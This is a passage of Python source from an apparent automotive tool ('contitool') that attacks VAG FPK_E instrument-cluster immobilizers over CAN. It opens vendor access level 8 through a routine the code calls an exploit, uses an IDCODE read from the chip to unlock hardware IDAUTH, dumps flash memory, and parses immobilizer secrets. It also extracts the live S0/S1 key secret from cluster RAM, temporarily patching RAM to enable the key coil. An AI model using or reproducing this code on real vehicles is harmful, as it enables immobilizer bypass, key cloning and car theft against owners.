                    reporter=reporter,
                )
                bf_path = out_dir / "Bflash.bin"
                atomic_write(bf_path, bf_bytes)
                bf_meta["output"] = str(bf_path)
                opt_results["bflash"] = bf_meta

            if read_cflash:
                step_no += 1
                reporter.step(step_no, total_steps, tr("Чтение CodeFlash (2 МБ)", "Reading CodeFlash (2 MB)"))
                cf_bytes_read, cf_meta = fpke_read_region_in_session(
                    link,
                    mode="direct",
                    source=FPKE_CFLASH_ADDR,
                    length=FPKE_CFLASH_SIZE,
                    chunk_size=500,
                    use_stream=eff_stream,
                    label="CodeFlash",
                    reporter=reporter,
                )
                cf_path = out_dir / "Cflash.bin"
                atomic_write(cf_path, cf_bytes_read)
                cf_meta["output"] = str(cf_path)
                opt_results["cflash"] = cf_meta
                cflash_bytes = cf_bytes_read

            step_no += 1
            reporter.step(
                step_no,
                total_steps,
                tr("Разбор данных DataFlash", "Analyzing DataFlash records"),
            )
            from contitool.core.fpke import extract_fpke_immo_passport

            secrets = analyze_fpke_dflash(dflash_bytes, cflash_bytes)
            immo_passport = extract_fpke_immo_passport(dflash_bytes, cflash_bytes)
            immo_passport_path = out_dir / "immo_passport.json"
            atomic_write(immo_passport_path, (json.dumps(immo_passport, ensure_ascii=False, indent=2) + "\n").encode("utf-8"))

            prof = _resolve_link_profile(link)
            live_pn = str(sup.get("part_number") or getattr(link, "_last_ident_pn", "") or "").strip()
            live_sw = str(sup.get("sw_version") or getattr(link, "_last_ident_sw", "") or "").strip()
            eff_sw = (
                str(prof["name"])
                if (
                    str(prof["name"]) == "1711"
                    and getattr(link, "_stack_profile_verified", False)
                    and live_sw == "1703"
                )
                else live_sw
            )
            target_label = (
                f"VAG FPK_E ({live_pn} SW {eff_sw})"
                if live_pn and eff_sw
                else (f"VAG FPK_E ({live_pn})" if live_pn else prof["target_label"])
            )
            extra_section: dict[str, Any] | None = (
                {
                    **extra_read_meta,
                    **extra_info,
                    "idauth": idauth_info,
                    "output": str(extra_path),
                }
                if extra_info is not None
                else None
            )
            report: dict[str, Any] = {
                "target": target_label,
                "sw_profile": prof["name"],
                "officially_supported": bool(sup["verified"]),
                "support_warning": sup["warning"],
                "timestamp_utc": datetime.now(timezone.utc).isoformat(),
                "port": port,
                "interface": interface,
                "via_gateway": bool(via_gateway),
                "gateway_bridged": bool(bridged),
                "frame_delay_s": frame_delay,
                "can_only": True,
                "target_keys_used": False,
                "flash_writes": False,
                "ident": list(ident) if ident else [],
                "exploit": exploit_info,
                "idauth": idauth_info,
                "extra_area": extra_info,
                "extra": extra_section,
                "dflash": {
                    **dflash_read_meta,
                    "first_16": dflash_bytes[:16].hex(),
                    "last_16": dflash_bytes[-16:].hex(),
                    "output": str(dflash_path),
                },
                "secrets": secrets,
                **opt_results,
                "wall_s": round(time.monotonic() - started, 3),
                "session_dir": str(out_dir),
                "report_path": str(report_path),
                "immo_passport_path": str(immo_passport_path),
                "can_log": str(can_log_path),
            }
            atomic_write(report_path, (json.dumps(report, ensure_ascii=False, indent=2) + "\n").encode("utf-8"))
            reporter.success(
                tr(
                    f"Память блока считана за {report['wall_s']:.1f} с. Папка: {out_dir}",
                    f"ECU memory read in {report['wall_s']:.1f} s. Folder: {out_dir}",
                )
            )
            return report
        finally:
            link.save_can_log(can_log_path)


def can_fpke_read_region(
    port: str,
    *,
    mode: str = "dflash",
    interface: str = "slcan",
    source: int | None = None,
    length: int | None = None,
    chunk_size: int = 500,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    use_stream: bool = False,
    blank_check_dflash: bool = False,
    idcode_hex: str | None = None,
    fd11_key_hex: str | None = None,
    output_path: Path | None = None,
    session_dir: Path | None = None,
    sw_profile: str | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Read one specific FPK_E memory region (`dflash`, `cflash`, `extra`, `uflash`, `bflash`, `direct`, or `known-key`).

    Note: `mode='dflash'` with `use_stream=False` follows the strict `audi-83a-keyless-can-access.md` specification:
    only vendor level 8 + UDS `0x23`, with NO `0x3D` writes and NO RAM applets.
    When `keep_open=True` (or when an active session link is already open), checks if vendor level 8 is already unlocked
    and only runs the level-8 exploit if needed.
    """
    from contitool.can.workflows import default_session_dir

    verify_fpke_self_tests()
    presets: dict[str, tuple[str, int, int, str]] = {
        "dflash": ("direct", FPKE_DFLASH_ADDR, FPKE_DFLASH_SIZE, "Dflash.bin"),
        "cflash": ("direct", FPKE_CFLASH_ADDR, FPKE_CFLASH_SIZE, "Cflash.bin"),
        "extra": ("bflash", FPKE_EXTRA_ADDR, FPKE_EXTRA_SIZE, "ExtraArea.bin"),
        "uflash": ("uflash", FPKE_UFLASH_ADDR, FPKE_UFLASH_SIZE, "Uflash.bin"),
        "bflash": ("bflash", FPKE_BFLASH_ADDR, FPKE_BFLASH_SIZE, "Bflash.bin"),
        "direct": ("direct", FPKE_DFLASH_ADDR if source is None else source, FPKE_DFLASH_SIZE if length is None else length, "Memory.bin"),
        "known-key": ("direct", FPKE_DFLASH_ADDR if source is None else source, FPKE_DFLASH_SIZE if length is None else length, "Dflash.bin"),
    }
    if mode not in presets:
        raise ValueError(f"Unsupported FPK_E read mode: {mode}")
    hw_mode, def_src, def_len, def_name = presets[mode]
    eff_source = def_src if source is None else source
    eff_length = def_len if length is None else length

    out_dir = session_dir or (output_path.parent if output_path is not None else default_session_dir(None, f"fpke_{mode}"))
    out_dir.mkdir(parents=True, exist_ok=True)
    bin_path = output_path or (out_dir / def_name)
    report_path = bin_path.with_suffix(".json")
    can_log_path = bin_path.with_suffix(".can.log")

    idcode_bytes = bytes.fromhex(idcode_hex) if idcode_hex else None
    if idcode_bytes is not None and len(idcode_bytes) != 16:
        raise ValueError("--idcode must contain exactly 16 bytes (32 hex chars)")

    started = time.monotonic()
    with _managed_fpke_session(
        port,
        interface=interface,
        log_path=out_dir / "can.jsonl",
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=(mode != "known-key"),
        sw_profile=sw_profile,
        reporter=reporter,
    ) as (link, bridged):
        eff_stream = use_stream and mode != "known-key" and (not via_gateway or bridged)
        eff_wake = min(wake_seconds, 2.0) if bridged else wake_seconds
        try:
            if mode == "known-key":
                if not fd11_key_hex:
                    raise ValueError("--fd11-key (16-byte hex) is required for known-key mode")
                key_bytes = bytes.fromhex(fd11_key_hex)
                link.start_keepalive()
                if eff_wake > 0 and not via_gateway:
                    time.sleep(eff_wake)
                reporter.step(1, 2, tr("Штатная авторизация FD11", "Standard FD11 authentication"))
                fd11_id = fpke_authenticate_fd11(link, key_bytes, reporter=reporter)
                access_info: dict[str, Any] = {"exploit": False, "vendor_level": 6, "fd11_identifier": fd11_id}
            else:
                reporter.step(1, 2, tr("Проверка доступа уровня 8 по CAN", "Checking level 8 CAN access"))
                access_info = _ensure_session_with_profile_fallback(
                    link,
                    frame_delay=frame_delay,
                    wake_seconds=eff_wake,
                    reporter=reporter,
                )

            idauth_meta: dict[str, Any] | None = None
            idauth_unlocked = False
            needs_dflash_bc = (
                blank_check_dflash
                and mode != "known-key"
                and eff_source == FPKE_DFLASH_ADDR
                and eff_length == FPKE_DFLASH_SIZE
                and hw_mode == "direct"
            )
            eff_idcode = idcode_bytes
            if needs_dflash_bc and eff_idcode is None:
                extra_for_id, _ = _read_verified_extra_area(
                    link,
                    label="Extra Area (IDCODE)",
                    reporter=reporter,
                )
                eff_idcode = bytes(extra_for_id[0x50:0x60])
            if eff_idcode is not None:
                idst_before = fpke_read_memory_0x23(link, IDST_ADDR, 4)
                idst_after = fpke_idauth(link, eff_idcode)
                if idst_after != b"\x00\x00\x00\x00":
                    with contextlib.suppress(Exception):
                        fpke_idauth(link, b"\x00" * 16)
                    raise RuntimeError(f"IDCODE rejected by hardware IDAUTH: IDST={idst_after.hex()}")
                idauth_unlocked = True
                idauth_meta = {"idst_before": idst_before.hex(), "idst_after_idcode": idst_after.hex()}

            reporter.step(2, 2, tr(f"Чтение памяти 0x{eff_source:08X} ({eff_length:,} Б)", f"Reading memory 0x{eff_source:08X} ({eff_length:,} B)"))
            try:
                if eff_source == FPKE_EXTRA_ADDR and eff_length >= 0x80 and hw_mode == "bflash":
                    data, read_meta = _read_verified_extra_area(
                        link,
                        length=eff_length,
                        label=mode.upper(),
                        reporter=reporter,
                    )
                elif eff_source == FPKE_DFLASH_ADDR and eff_length == FPKE_DFLASH_SIZE and hw_mode == "direct":
                    data, read_meta = _read_verified_dflash(
                        link,
                        chunk_size=chunk_size,
                        use_stream=eff_stream,
                        label=mode.upper(),
                        reporter=reporter,
                    )
                    if needs_dflash_bc and idauth_unlocked:
                        data = _apply_dflash_hardware_blank_check(
                            link,
                            data,
                            read_meta,
                            reporter=reporter,
                        )
                    else:
                        read_meta["blank_checked"] = False
                else:
                    data, read_meta = fpke_read_region_in_session(
                        link,
                        mode=hw_mode,
                        source=eff_source,
                        length=eff_length,
                        chunk_size=chunk_size,
                        use_stream=eff_stream,
                        label=mode.upper(),
                        reporter=reporter,
                    )
            finally:
                if idauth_unlocked and idauth_meta is not None:
                    idst_relock = b""
                    with contextlib.suppress(Exception):
                        idst_relock = fpke_idauth(link, b"\x00" * 16)
                    idauth_meta["idst_after_relock"] = idst_relock.hex()

            if eff_source == FPKE_EXTRA_ADDR and len(data) >= 0x80:
                validate_fpke_extra_area(data)

            atomic_write(bin_path, data)
            prof = _resolve_link_profile(link)
            sup = _check_fpke_link_support(link, reporter=reporter)
            report: dict[str, Any] = {
                "target": prof["target_label"],
                "sw_profile": prof["name"],
                "officially_supported": bool(sup["verified"]),
                "support_warning": sup["warning"],
                "timestamp_utc": datetime.now(timezone.utc).isoformat(),
                "port": port,
                "interface": interface,
                "via_gateway": bool(via_gateway),
                "gateway_bridged": bool(bridged),
                "mode": mode,
                "can_only": True,
                "target_keys_used": mode == "known-key",
                "flash_writes": False,
                "access": access_info,
                "read": read_meta,
                "idauth": idauth_meta,
                "wall_s": round(time.monotonic() - started, 3),
                "output": str(bin_path),
                "report_path": str(report_path),
                "can_log": str(can_log_path),
                "session_dir": str(out_dir),
            }
            if eff_source == FPKE_EXTRA_ADDR and len(data) == FPKE_EXTRA_SIZE:
                report["extra_analysis"] = analyze_fpke_extra_area(data)
            elif eff_source == FPKE_DFLASH_ADDR and len(data) == FPKE_DFLASH_SIZE:
                report["secrets"] = analyze_fpke_dflash(data)

            atomic_write(report_path, (json.dumps(report, ensure_ascii=False, indent=2) + "\n").encode("utf-8"))
            return report
        finally:
            link.save_can_log(can_log_path)


# ────────────────────────────── Cluster Diagnostic & Service Procedures ──────────────────────────────


def fpke_run_procedure(
    link: FpkeCanLink,
    proc_id: str,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Execute a diagnostic or bench procedure on `link` (keeping the CAN link open)."""
    link.start_keepalive()

    if proc_id == "ensure_level8":
        info = fpke_ensure_level8(link, frame_delay=frame_delay, wake_seconds=wake_seconds, reporter=reporter)
        reused = bool(info.get("reused_session"))
        msg = (
            tr("Доступ уровня 8 уже открыт.", "Access level 8 is already unlocked.")
            if reused
            else tr("Доступ уровня 8 успешно открыт.", "Access level 8 unlocked.")
        )
        reporter.success(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg, "details": info}

    if proc_id == "immo_status":
        from contitool.core.fpke import decode_fpke_02ed, decode_fpke_02ee

        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        st_02ed = link.request_uds(b"\x22\x02\xed", 0x62, timeout=2.0)[3:]
        st_02ef = link.request_uds(b"\x22\x02\xef", 0x62, timeout=2.0)[3:]
        st_03de = link.request_uds(b"\x22\x03\xde", 0x62, timeout=2.0)[3:]
        st_02e0 = link.request_uds(b"\x22\x02\xe0", 0x62, timeout=2.0)[3:]
        st_02ee: bytes | None = None
        with contextlib.suppress(Exception):
            st_02ee = link.request_uds(b"\x22\x02\xee", 0x62, timeout=1.5)[3:]

        d_02ed = decode_fpke_02ed(st_02ed)
        d_02ee = decode_fpke_02ee(st_02ee) if st_02ee else None
        mode_fam = d_02ed["life_state"]
        learned = d_02ed["learned_keys"]
        rem_keys = d_02ed["remaining_keys"]
        p_class_hex = d_02ed["power_class_hex"]
        cp_cnt = int.from_bytes(st_03de[:2], "big") if len(st_03de) >= 2 else 0
        lock_mins = list(st_02ef[:6])
        max_lock = max(lock_mins) if lock_mins else 0
        mode_txt = {
            1: tr("заводской режим", "virgin mode"),
            2: tr("рабочий режим", "normal mode"),
            3: tr("обучение ключей", "key learning mode"),
        }.get(mode_fam, tr(f"режим {mode_fam}", f"mode {mode_fam}"))
        lock_txt = (
            tr(f"таймер блокировки: {max_lock} мин", f"lockout timer: {max_lock} min")
            if max_lock > 0
            else tr("блокировок нет", "no lockouts")
        )
        pc_txt = f" • PowerClass: {p_class_hex}" if p_class_hex else ""
        msg = tr(
            f"Иммобилайзер: {mode_txt}{pc_txt} • Ключей: {learned} (свободно: {rem_keys}) • {lock_txt}",
            f"Immobilizer: {mode_txt}{pc_txt} • Keys: {learned} (free: {rem_keys}) • {lock_txt}",
        )
        if cp_cnt:
            msg += tr(f" • Счётчик CP: {cp_cnt}", f" • CP counter: {cp_cnt}")
        reporter.info(msg)
        return {
            "procedure": proc_id,
            "ok": True,
            "summary": msg,
            "mode_family": mode_fam,
            "power_class": d_02ed["power_class"],
            "power_class_hex": p_class_hex,
            "identity_counter": d_02ed["identity_counter"],
            "brand_id": d_02ed["brand_id"],
            "keyless_coded": d_02ed["keyless_coded"],
            "learned_keys": learned,
            "remaining_keys": rem_keys,
            "cp_counter": cp_cnt,
            "lockout_minutes": lock_mins,
            "challenge_r": st_02e0.hex().upper(),
            "slaves_02ee": d_02ee,
        }

    if proc_id == "read_dtc":
        from contitool.core import dtc as dtc_mod

        resp = link.request_uds(b"\x19\x02\xff", 0x59, timeout=3.0)
        active_dtcs: list[dict[str, Any]] = []
        stored_dtcs: list[dict[str, Any]] = []
        untested_count = 0
        # 59 02 <status_availability_mask> [DTC_hi DTC_mid DTC_lo status] * N
        for off in range(3, len(resp) - 3, 4):
            code = int.from_bytes(resp[off : off + 3], "big")
            status = resp[off + 3]
            grp = dtc_mod.group(status)
            if grp == "untested":
                untested_count += 1
                continue
            disp, desc = dtc_mod.describe_fpke(code)
            entry = {
                "code": f"0x{code:06X}",
                "code_int": code,
                "display": disp,
                "description": desc,
                "status": f"0x{status:02X}",
                "status_text": dtc_mod.status_text(status),
                "group": grp,
                "active": grp == "active",
            }
            if grp == "active":
                active_dtcs.append(entry)
            else:
                stored_dtcs.append(entry)

        dtcs = active_dtcs + stored_dtcs
        if dtcs:
            preview = "; ".join(f"{d['display']} — {d['description']}" for d in dtcs[:2])
            if len(dtcs) > 2:
                preview += tr(f" и ещё {len(dtcs) - 2}", f" and {len(dtcs) - 2} more")
            msg = tr(
                f"Найдено ошибок: {len(dtcs)} (активных: {len(active_dtcs)}, в памяти: {len(stored_dtcs)}) — {preview}",
                f"Found {len(dtcs)} fault(s) ({len(active_dtcs)} active, {len(stored_dtcs)} stored) — {preview}",
            )
            reporter.info(
                tr(
                    f"Найдено ошибок: {len(dtcs)} (активных: {len(active_dtcs)}, сохранённых: {len(stored_dtcs)})",
                    f"Found {len(dtcs)} fault(s) ({len(active_dtcs)} active, {len(stored_dtcs)} stored)",
                )
            )
            for d in dtcs:
                state_lbl = tr("активна", "active") if d["active"] else tr("в памяти", "stored")
                reporter.info(f"  [{state_lbl}] {d['display']} — {d['description']}")
        else:
            msg = tr("Ошибок в памяти блока нет.", "No trouble codes stored in the unit.")
            reporter.info(msg)
        return {
            "procedure": proc_id,
            "ok": True,
            "summary": msg,
            "dtcs": dtcs,
            "active_count": len(active_dtcs),
            "stored_count": len(stored_dtcs),
            "untested_count": untested_count,
        }

    if proc_id == "clear_dtc":
        link.request_uds(b"\x14\xff\xff\xff", 0x54, timeout=3.0)
        msg = tr("Ошибки блока сброшены.", "Fault codes cleared.")
        reporter.success(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg}

    if proc_id == "key_poll":
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        coil_id: str | None = None
        with contextlib.suppress(Exception):
            r_02e4 = link.request_uds(b"\x22\x02\xe4", 0x62, timeout=3.5)
            if len(r_02e4) >= 7:
                raw_id = r_02e4[3:7]
                if raw_id not in (b"\x00" * 4, b"\xff" * 4):
                    coil_id = raw_id.hex().upper()
        if coil_id:
            msg = tr(
                f"Штатная катушка: обнаружен транспондер ID {coil_id}.",
                f"Stock LF coil: transponder ID {coil_id} detected.",
            )
            reporter.info(msg)
            return {"procedure": proc_id, "ok": True, "summary": msg, "coil_key_id": coil_id, "raw": coil_id.lower()}

        r_start = b""
        r_res = b""
        with contextlib.suppress(Exception):
            r_start = link.request_uds(b"\x31\x01\x04\x3d\x00", 0x71, timeout=4.0)
            r_res = link.request_uds(b"\x31\x03\x04\x3d", 0x71, timeout=4.0)
        tail = r_res[4:] if len(r_res) > 4 else r_start[4:]
        if not tail or all(b == 0 for b in tail):
            msg = tr("Опрос считывателя ключей выполнен (транспондер не поднесён).", "Key reader polled (no transponder detected).")
        else:
            msg = tr(
                f"Опрос считывателя ключей выполнен (ответ: {tail.hex(' ').upper()}).",
                f"Key reader polled (response: {tail.hex(' ').upper()}).",
            )
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg, "coil_key_id": None, "raw": r_res.hex()}

    if proc_id == "prog_precond":
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        r_pre = link.request_uds(b"\x31\x01\x02\x03", 0x71, timeout=3.0)
        tail = r_pre[4:]
        msg = (
            tr("Условия программирования выполнены (блокировок нет).", "Programming preconditions met (clear).")
            if not tail or all(b == 0 for b in tail)
            else tr(
                f"Есть ограничения условий программирования: {tail.hex(' ').upper()}",
                f"Programming precondition restrictions: {tail.hex(' ').upper()}",
            )
        )
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg, "raw": r_pre.hex()}

    if proc_id == "cp_activate":
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        link.request_uds(bytes.fromhex("2f034803ff000000"), 0x6F, timeout=3.0)
        msg = tr("Защита компонентов принудительно активирована.", "Component protection forced active.")
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg}

    if proc_id == "ecu_reset":
        link.request_uds(b"\x11\x02", 0x51, timeout=2.0)
        link.level8_active = False
        msg = tr("Команда отправлена — блок перезагружается.", "Reset command sent — unit is restarting.")
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg}

    raise ValueError(f"Unknown FPK_E procedure: {proc_id}")


# ────────────────────────────── Stock LF Coil Key Learning Procedures ──────────────────────────────


def fpke_coil_poll_transponder(
    link: FpkeCanLink,
    *,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Read live immobilizer state (`02ED`, `02EF`, `02E0`, `02EE`), coil transponder ID (`02E4`), and learned key IDs (`02E5..02EC`)."""
    from contitool.core.fpke import decode_fpke_02ed, decode_fpke_02ee

    link.start_keepalive()
    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    st_02ed = link.request_uds(b"\x22\x02\xed", 0x62, timeout=2.0)[3:]
    st_02ef = link.request_uds(b"\x22\x02\xef", 0x62, timeout=2.0)[3:]
    st_02e0 = link.request_uds(b"\x22\x02\xe0", 0x62, timeout=2.0)[3:]
    st_02ee: bytes | None = None
    with contextlib.suppress(Exception):
        st_02ee = link.request_uds(b"\x22\x02\xee", 0x62, timeout=3.5)[3:]

    d_02ed = decode_fpke_02ed(st_02ed)
    d_02ee = decode_fpke_02ee(st_02ee) if st_02ee else None
    mode_fam = int(d_02ed["life_state"])
    learned = int(d_02ed["learned_keys"])
    rem_keys = int(d_02ed["remaining_keys"])
    lock_mins = list(st_02ef[:6])

    coil_key_id: str | None = None
    coil_key_raw_hex: str | None = None
    with contextlib.suppress(Exception):
        r_02e4 = link.request_uds(b"\x22\x02\xe4", 0x62, timeout=3.5)
        if len(r_02e4) >= 7:
            id_bytes = r_02e4[3:7]
            if id_bytes not in (b"\x00" * 4, b"\xff" * 4):
                coil_key_id = id_bytes.hex().upper()
                coil_key_raw_hex = id_bytes[::-1].hex().upper()

    learned_key_ids: list[str] = []
    for k in range(min(8, max(0, learned))):
        did = 0x02E5 + k
        with contextlib.suppress(Exception):
            rk = link.request_uds(bytes([0x22, (did >> 8) & 0xFF, did & 0xFF]), 0x62, timeout=1.5)
            if len(rk) >= 7:
                learned_key_ids.append(rk[3:7].hex().upper())

    tp_known = bool(d_02ee.get("transponder_known")) if d_02ee else False
    tp_locked = bool(d_02ee.get("transponder_locked")) if d_02ee else False
    tp_var_ok = bool(d_02ee.get("transponder_var_ok")) if d_02ee else False
    if coil_key_id and coil_key_id in learned_key_ids:
        tp_known = True

    mode_txt = {
        1: tr("заводской (0)", "virgin (0)"),
        2: tr("рабочий (1–2)", "normal (1–2)"),
        3: tr("обучение ключей (3–5)", "key learning (3–5)"),
    }.get(mode_fam, tr(f"режим {mode_fam}", f"mode {mode_fam}"))
    if coil_key_id:
        if tp_known:
            state_tag = tr("свой обученный", "known/learned")
        elif tp_locked:
            state_tag = tr("ЗАЛОЧЕН под чужое авто — б/у", "LOCKED to another vehicle — used")
        elif d_02ee is not None:
            state_tag = tr("чистый / незалочен", "blank / unlocked")
        else:
            state_tag = ""
        coil_txt = (
            tr(f"чип в катушке: {coil_key_id} ({state_tag})", f"chip in coil: {coil_key_id} ({state_tag})")
            if state_tag
            else tr(f"чип в катушке: {coil_key_id}", f"chip in coil: {coil_key_id}")
        )
    else:
        coil_txt = tr("чип в катушке не обнаружен", "no chip detected in coil")
    msg = tr(
        f"Катушка LF: {coil_txt} • Режим: {mode_txt} • Обучено: {learned} (осталось: {rem_keys})",
        f"LF Coil: {coil_txt} • Mode: {mode_txt} • Learned: {learned} (remaining: {rem_keys})",
    )
    reporter.info(msg)
    return {
        "ok": True,
        "summary": msg,
        "coil_key_id": coil_key_id,
        "coil_key_raw_hex": coil_key_raw_hex,
        "learned_key_ids": learned_key_ids,
        "learned_keys": learned,
        "remaining_keys": rem_keys,
        "mode_family": mode_fam,
        "power_class": d_02ed["power_class"],
        "power_class_hex": d_02ed["power_class_hex"],
        "keyless_coded": d_02ed["keyless_coded"],
        "lockout_minutes": lock_mins,
        "challenge_r": st_02e0.hex().upper(),
        "slaves_02ee": d_02ee,
        "transponder_known": tp_known,
        "transponder_locked": tp_locked,
        "transponder_var_ok": tp_var_ok,
    }


def fpke_extract_live_s0_s1_from_coil(
    link: FpkeCanLink,
    *,
    expected_crc_a_le: bytes | str | None = None,
    expected_crc_b_le: bytes | str | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    poll_timeout: float = 4.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Extract live 32-byte `S0 || S1` (`Slot A / Slot B`) from cluster RAM when a working key is recognized by the coil.

    Checks SW 83A RAM (`0xFEDF2D44`, flag `0xFEDF2D79`, EEL 0x69 `0xFEDF1E2C`) and SW 1703 RAM (`0xFEDF5650`,
    flag `0xFEDF5685`, EEL 0x69 `0xFEDF4A58`), verifying `CRC-32(Slot A)` and `CRC-32(Slot B)` against `EEL 0x68`.
    """
    from contitool.core.fpke import fpke_verify_s0_s1

    link.start_keepalive()
    fpke_ensure_level8(link, frame_delay=frame_delay, wake_seconds=wake_seconds, reporter=reporter)

    # Trigger a quick coil read in 10 03 first so the LF reader is active, then switch back to 10 60 for 0x23
    coil_key_id: str | None = None
    with contextlib.suppress(Exception):
        link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
        r_02e4 = link.request_uds(b"\x22\x02\xe4", 0x62, timeout=2.5)
        if len(r_02e4) >= 7 and r_02e4[3:7] not in (b"\x00" * 4, b"\xff" * 4):
            coil_key_id = r_02e4[3:7].hex().upper()
    link.request_uds(b"\x10\x60", 0x50, timeout=2.0)

    _, detected_r68_base, _ = _detect_fpke_nvm_ram_bases(link)
    active_prof = _resolve_link_profile(link)
    for p_dict in FPKE_PROFILES.values():
        if int(p_dict["ram_eel68_addr"]) == detected_r68_base:
            active_prof = p_dict
            break
    p_tag = str(active_prof["name"]).upper()
    s0_a = int(active_prof["ram_s0_addr"])
    e69_a = int(active_prof["ram_eel69_addr"])
    candidates: tuple[tuple[str, int, int | None, int | None, int | None], ...] = (
        (
            f"SW {p_tag} Slot RAM (0x{s0_a:08X})",
            s0_a,
            int(active_prof["ram_slots_flag_addr"]),
            int(active_prof["ram_recog_state_addr"]),
            int(active_prof["ram_last_key_id_addr"]),
        ),
        (f"SW {p_tag} EEL 0x69 RAM (0x{e69_a:08X})", e69_a, None, None, None),
    )

    deadline = time.monotonic() + max(0.3, poll_timeout)
    last_recog_state: int | None = None
    last_slots_flag: int | None = None
    restored_kessy: tuple[int, int] | None = None
    attempt_idx = 0

    try:
        while True:
            reporter.check_cancelled()
            for src_label, s0_addr, flag_addr, recog_addr, id_addr in candidates:
                with contextlib.suppress(Exception):
                    raw_32 = fpke_read_memory_0x23(link, s0_addr, 32)
                    if len(raw_32) != 32:
                        continue
                    s0, s1 = raw_32[:16], raw_32[16:32]
                    fl_val: int | None = None
                    rc_val: int | None = None
                    if flag_addr is not None:
                        fl_val = fpke_read_memory_0x23(link, flag_addr, 1)[0]
                        last_slots_flag = fl_val
                    if recog_addr is not None:
                        rc_val = fpke_read_memory_0x23(link, recog_addr, 1)[0]
                        last_recog_state = rc_val
                    if id_addr is not None and not coil_key_id:
                        raw_kid = fpke_read_memory_0x23(link, id_addr, 4)
                        if raw_kid not in (b"\x00" * 4, b"\xff" * 4):
                            coil_key_id = raw_kid[::-1].hex().upper()

                    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
                    eel69_present = False
                    if flag_addr is None and expected_crc_a_le is None:
                        with contextlib.suppress(Exception):
                            immo_flags = fpke_read_memory_0x23(link, detected_r68_base + 0x42, 1)[0]
                            eel69_present = immo_flags != 0xFF and bool(immo_flags & 0x01)
                    if ver["valid"] and (expected_crc_a_le is not None or fl_val == 0x03 or (flag_addr is None and eel69_present)):
                        msg = tr(
                            f"Секрет S0/S1 считан из {src_label} и подтверждён по CRC-32 (A={ver['crc_a_le_hex']}, B={ver['crc_b_le_hex']}).",
                            f"Secret S0/S1 extracted from {src_label} and verified by CRC-32 (A={ver['crc_a_le_hex']}, B={ver['crc_b_le_hex']}).",
                        )
                        reporter.success(msg)
                        return {
                            "ok": True,
                            "summary": msg,
                            **ver,
                            "source": src_label,
                            "source_addr": f"0x{s0_addr:08X}",
                            "coil_key_id": coil_key_id,
                            "slots_flag": fl_val,
                            "recog_state": rc_val,
                        }

            # On a KESSY unit (0x5303 bit 7 = 0x80), temporarily enable the local LF coil in RAM while polling
            if attempt_idx == 0 and restored_kessy is None and poll_timeout >= 0.5 and time.monotonic() < deadline:
                _, r68_base, _ = _detect_fpke_nvm_ram_bases(link)
                with contextlib.suppress(Exception):
                    orig_5303 = fpke_read_memory_0x23(link, r68_base + 0x4B, 1)[0]
                    if orig_5303 not in (0xAA, 0xFF) and (orig_5303 & 0x80):
                        fpke_write_memory_0x3d(link, r68_base + 0x4B, bytes([orig_5303 & ~0x80]))
                        restored_kessy = (r68_base + 0x4B, orig_5303)

            attempt_idx += 1
            if time.monotonic() >= deadline:
                break
            time.sleep(0.35)
    finally:
        if restored_kessy is not None:
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x60", 0x50, timeout=1.5)
                fpke_write_memory_0x3d(link, restored_kessy[0], bytes([restored_kessy[1]]))

    # Fallback: if expected CRC-32(A/B) are known, scan .secdata RAM (0xFEDF1D00..0xFEDF6400) in 256-byte pages
    if expected_crc_a_le and expected_crc_b_le:
        for page_addr in range(0xFEDF1D00, 0xFEDF6400, 0xE0):
            reporter.check_cancelled()
            with contextlib.suppress(Exception):
                chunk = fpke_read_memory_0x23(link, page_addr, 0x100)
                for off in range(0, len(chunk) - 32, 4):
                    s0, s1 = chunk[off : off + 16], chunk[off + 16 : off + 32]
                    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
                    if ver["valid"]:
                        hit_addr = page_addr + off
                        src_label = f"RAM scan (0x{hit_addr:08X})"
                        msg = tr(
                            f"Секрет S0/S1 найден в {src_label} по совпадению CRC-32 A/B.",
                            f"Secret S0/S1 found in {src_label} via CRC-32 A/B match.",
                        )
                        reporter.success(msg)
                        return {
                            "ok": True,
                            "summary": msg,
                            **ver,
                            "source": src_label,
                            "source_addr": f"0x{hit_addr:08X}",
                            "coil_key_id": coil_key_id,
                            "slots_flag": last_slots_flag,
                            "recog_state": last_recog_state,
                        }

    raise RuntimeError(
        tr(
            f"Слоты A/B ещё не загружены в ОЗУ панели приборов (флаг слотов={last_slots_flag}, состояние={last_recog_state}). "
            "Приложите рабочий ключ (Ключ 1) к штатной катушке при включённом зажигании, подождите 1–2 с и повторите.",
            f"Slots A/B are not loaded in cluster RAM yet (slots_flag={last_slots_flag}, recog_state={last_recog_state}). "
            "Hold a working key (Key 1) against the stock LF coil with ignition ON, wait 1–2 s, and retry.",
        )
    )


def _detect_fpke_nvm_ram_bases(link: FpkeCanLink, kc_hex: str = "") -> tuple[int, int, int]:
    """Return `(r67_base, r68_base, r69_base)` in `.secdata` RAM for the active FPK_E firmware profile."""
